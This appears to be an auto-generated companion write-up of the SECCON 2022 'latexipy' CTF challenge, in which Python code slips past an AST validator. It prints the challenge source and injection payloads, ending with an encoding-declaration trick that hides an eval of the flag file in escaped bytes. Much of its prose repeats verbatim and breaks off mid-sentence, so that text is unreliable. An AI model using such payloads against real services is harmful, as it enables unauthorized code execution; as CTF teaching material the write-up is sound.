# latexipy

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E8D2B07A3FC3919F`
> Repository: justcatthefish/ctf-writeups
> Original path: 2022-11-12-SECCONQuals/latexipy/README.md
> Source: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2022-11-12-SECCONQuals/latexipy/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** 2022 11 12 SECCONQuals
**Difficulty:** 

## Description

The application makes use of Google's *latexify_py* library - Python package which compiles Python source code to a corresponding Latex expression. It reads our input, awaiting a proper python function definition, ended with \_\_EOF\_\_ string: It parses input into AST - Abstract Syntax Tree - and then it goes through few checks: 1. Verification if the parsing went alright - if type(root) is not ast.Module 2. Check if there is only one element in the body - if len(root.body) != 1 3. If the first parsed element is the function definition - if type(fn) is not ast.FunctionDef 4. If the function does not include any decorators, type annotations or default parameters - it unparses the function to

## Concept

The application makes use of Google's *latexify_py* library - Python package which compiles Python source code to a corresponding Latex expression. It reads our input, awaiting a proper python function definition, ended with \_\_EOF\_\_ string: It parses input into AST - Abstract Syntax Tree - and then it goes through few checks: 1. Verification if the parsing went alright - if type(root) is not ast.Module 2. Check if there is only one element in the body - if len(root.body) != 1 3. If the first parsed element is the function definition - if type(fn) is not ast.FunctionDef 4. If the function does not include any decorators, type annotations or default parameters - it unparses the function to

## Objective

Reproduce the documented solution for latexipy and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Application
- Application (command 2)
- Application (command 3)
- Automatically executed code

## Tools

netcat, python, pwntools, file

## Phases

### analysis: Application

The application makes use of Google's *latexify_py* library - Python package which compiles Python source code to a corresponding Latex expression. It reads our input, awaiting a proper python function definition, ended with \_\_EOF\_\_ string: It parses input into AST - Abstract Syntax Tree - and then it goes through few checks: 1. Verification if the parsing went alright - if type(root) is not ast.Module 2. Check if there is only one element in the body - if len(root.body) != 1 3. If the first

```python
"""
E.g.
def solve(a, b, c):
    return (-b + math.sqrt(b**2 - 4*a*c)) / (2*a)
__EOF__
"""

source = ""
while True:
    line = sys.stdin.readline()
    if line.startswith("__EOF__"):
        break
    source += line
```

### analysis: Application (command 2)

The application makes use of Google's *latexify_py* library - Python package which compiles Python source code to a corresponding Latex expression. It reads our input, awaiting a proper python function definition, ended with \_\_EOF\_\_ string: It parses input into AST - Abstract Syntax Tree - and then it goes through few checks: 1. Verification if the parsing went alright - if type(root) is not ast.Module 2. Check if there is only one element in the body - if len(root.body) != 1 3. If the first

```python
def get_fn_name(source: str) -> str | None:
    root = ast.parse(source)
    if type(root) is not ast.Module:
        return None
    if len(root.body) != 1:
        return None

    fn = root.body[0]
    if type(fn) is not ast.FunctionDef:
        return None

    fn.body.clear()
    if not re.fullmatch(r"def \w+\((\w+(, \w+)*)?\):", ast.unparse(fn)):
        # You must define a function without decorators, type annotations, and so on.
        return None

    return str(fn.name)

name = get_fn_name(source)
if name is None:
    print("Invalid source")
    exit(1)
```

### analysis: Application (command 3)

The application makes use of Google's *latexify_py* library - Python package which compiles Python source code to a corresponding Latex expression. It reads our input, awaiting a proper python function definition, ended with \_\_EOF\_\_ string: It parses input into AST - Abstract Syntax Tree - and then it goes through few checks: 1. Verification if the parsing went alright - if type(root) is not ast.Module 2. Check if there is only one element in the body - if len(root.body) != 1 3. If the first

```python
source += f"""
import latexify
__builtins__["print"](latexify.get_latex({name}))
"""

with tempfile.NamedTemporaryFile(suffix=".py") as file:
    file.write(source.encode())
    file.flush()

    print()
    print("Result:")
    spec = util.spec_from_file_location("tmp", file.name)
    spec.loader.exec_module(util.module_from_spec(spec))
```

### analysis: Automatically executed code

We cannot just add a line print(os.system('cat flag.txt')), as it wouldn't pass the validation. But - if we would somehow be able to add default parameter to the function or decorator - then we would be able to do this. Check this example: Python by default would 'prepare' the default arguments or wrappers - the result of it would be: As we had to start our input from clear function definition, we experimented around trying to nest a function in the function, something like:

```python
import os

def test(a, b=os.system('cat flag.txt')):
    return a+b

def test2(func):
    os.system('cat flag.txt')

@test2
def test3():
    return 'test'

print("test")
```

### analysis: Automatically executed code (command 2)

We cannot just add a line print(os.system('cat flag.txt')), as it wouldn't pass the validation. But - if we would somehow be able to add default parameter to the function or decorator - then we would be able to do this. Check this example: Python by default would 'prepare' the default arguments or wrappers - the result of it would be: As we had to start our input from clear function definition, we experimented around trying to nest a function in the function, something like:

Documented artifact:
<REDACTED_FLAG>
<REDACTED_FLAG>
test

### analysis: Automatically executed code (command 3)

We cannot just add a line print(os.system('cat flag.txt')), as it wouldn't pass the validation. But - if we would somehow be able to add default parameter to the function or decorator - then we would be able to do this. Check this example: Python by default would 'prepare' the default arguments or wrappers - the result of it would be: As we had to start our input from clear function definition, we experimented around trying to nest a function in the function, something like:

```python
def test():
    def test2(a=print('test'))
        return a
    pass
```

### exploitation: Injecting the code into the ```name``` and breaking validation using Unicode characters

So what if we would be able to somehow ommit the validation using some Unicode? Or maybe inject the code into the name value? Something like: Although Python documentation about lexical analysis didn't give a lot of hope, we still tried it. The code above didn't work, so we tried searching for some unicode characters: All identifiers are converted into the normal form NFKC while parsing; comparison of identifiers is based on NFKC. There were a lot of characters - so we tried to limit this to som

```python
def A'))code_here(a,b):
    pass
```

### exploitation: Injecting the code into the ```name``` and breaking validation using Unicode characters (command 2)

So what if we would be able to somehow ommit the validation using some Unicode? Or maybe inject the code into the name value? Something like: Although Python documentation about lexical analysis didn't give a lot of hope, we still tried it. The code above didn't work, so we tried searching for some unicode characters: All identifiers are converted into the normal form NFKC while parsing; comparison of identifiers is based on NFKC. There were a lot of characters - so we tried to limit this to som

```python
import unicodedata

for i in range(2**16):
    a = chr(i)
    x = unicodedata.normalize('NFKC', a)
    if x.isprintable() and a != x:
        print(i, chr(i), x)
```

### exploitation: Injecting the code into the ```name``` and breaking validation using Unicode characters (command 3)

So what if we would be able to somehow ommit the validation using some Unicode? Or maybe inject the code into the name value? Something like: Although Python documentation about lexical analysis didn't give a lot of hope, we still tried it. The code above didn't work, so we tried searching for some unicode characters: All identifiers are converted into the normal form NFKC while parsing; comparison of identifiers is based on NFKC. There were a lot of characters - so we tried to limit this to som

```python
if x == '(':
...
if x == '=':
...
if x == ')':
```

### analysis: Bug in latexify_py

We went through new commits and issues, if any of them is connected with any bug. Unfortunately, there were only new functionalities added. We went through the code which compiles Python into Latex, but again - nothing here... Or? This piece of code was found: dill extends python’s pickle module for serializing and de-serializing python objects to the majority of the built-in python types We had this crazy idea - what if somehow we would get this Exception and maybe find some deserialization bug

```python
def get_latex(fn, *args, **kwargs):
    try:
        source = inspect.getsource(fn)
    # pylint: disable=broad-except
    except Exception:
        # Maybe running on console.
        source = dill.source.getsource(fn)
```

### analysis: PEP 263

Hey, encoding declaration is working and passing the validation ~GwynBleidD, few hours into the task I want you all to meet PEP, PEP 263 - called also *Defining Python Source Code Encodings*. This little enhancement proposal is adding a possibility to define a sourcefile encoding, by adding a comment (in first or second line): Possible encodings are listed here

```python
#Encoding:
```

### exploitation: Exploitation

I've got old presentation where I described this one, I forgot about it ~Disconnect3d We tried an old exploit: ~~and as it happens, somehow AST Parser not always properly reads it, because it failed the validation~~ - the debug said, we had two elements in the AST body: And the above result is because of the mistake in our script, as we were using pwntools like that: When we had to use rawstring, so rather something like: mrarm wasn't using pwntools, and by just connecting straight to the task a

```python
# Encoding: Unicode_Escape\r\145\166\141\154\050\157\160\145\156 \050\042\146\154\141\147\042\051\056 \162\145\141\144\050\061\060\062\064 \051\051

def foo():
    pass

__EOF__
```

## Source

- Repository: `justcatthefish/ctf-writeups`
- Path: `2022-11-12-SECCONQuals/latexipy/README.md`
- Commit: `a4f88dd9865412f41b1981fa88e5893db01e20cc`
- URL: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2022-11-12-SECCONQuals/latexipy/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
